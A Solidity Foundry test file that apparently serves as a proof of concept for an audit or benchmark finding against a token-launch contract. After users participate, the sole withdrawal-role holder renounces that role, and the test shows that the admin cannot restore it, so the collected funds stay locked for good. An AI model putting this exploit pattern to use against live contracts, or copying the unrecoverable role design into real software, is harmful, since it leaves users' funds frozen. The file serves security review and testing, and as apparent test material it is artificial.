// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L00_r3 is ExhibitHarness {
    function _createFinalizedGroup() private returns (bytes32 groupId) {
        groupId = keccak256("exploitGroup");
        uint256 dec = 10 ** launch.tokenDecimals();
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * dec, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * dec,
            minTokenAmountPerUser: 500 * dec,
            maxTokenAmountPerUser: 3000 * dec,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
    }

    function _participate(bytes32 groupId) private {
        uint256 tokenAmount = 1000 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: keccak256("exploitParticipation"),
            userId: keccak256("exploitUser"),
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 currencyAmount = _getCurrencyAmount(groupId, address(currency), tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), currencyAmount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _protocol(address(launch));
        _attacker(testWithdrawalAddress);
        _victim(user1);
        _measureToken(address(currency));

        bytes32 groupId = _createFinalizedGroup();
        _participate(groupId);

        vm.prank(manager);
        launch.setLaunchGroupStatus(groupId, LaunchGroupStatus.COMPLETED);

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(withdrawable, 0);

        bytes32 wdRole = launch.WITHDRAWAL_ROLE();
        address wd = testWithdrawalAddress;
        assertTrue(launch.hasRole(wdRole, wd));

        // Sole withdrawal-role member renounces (simulating key loss / unavailability).
        vm.prank(wd);
        launch.renounceRole(wdRole, wd);
        assertFalse(launch.hasRole(wdRole, wd));

        address newWd = address(0xBEEF);

        // Admin (DEFAULT_ADMIN_ROLE) cannot repopulate WITHDRAWAL_ROLE.
        vm.prank(admin.addr);
        vm.expectRevert();
        launch.grantRole(wdRole, newWd);

        // Admin cannot set a fresh withdrawal address either.
        vm.prank(admin.addr);
        vm.expectRevert();
        launch.setWithdrawalAddress(newWd);

        // Funds are permanently locked: withdraw is uncallable by anyone.
        vm.prank(admin.addr);
        vm.expectRevert();
        launch.withdraw(address(currency), withdrawable);

        assertEq(launch.getWithdrawableAmountByCurrency(address(currency)), withdrawable);
    }
}
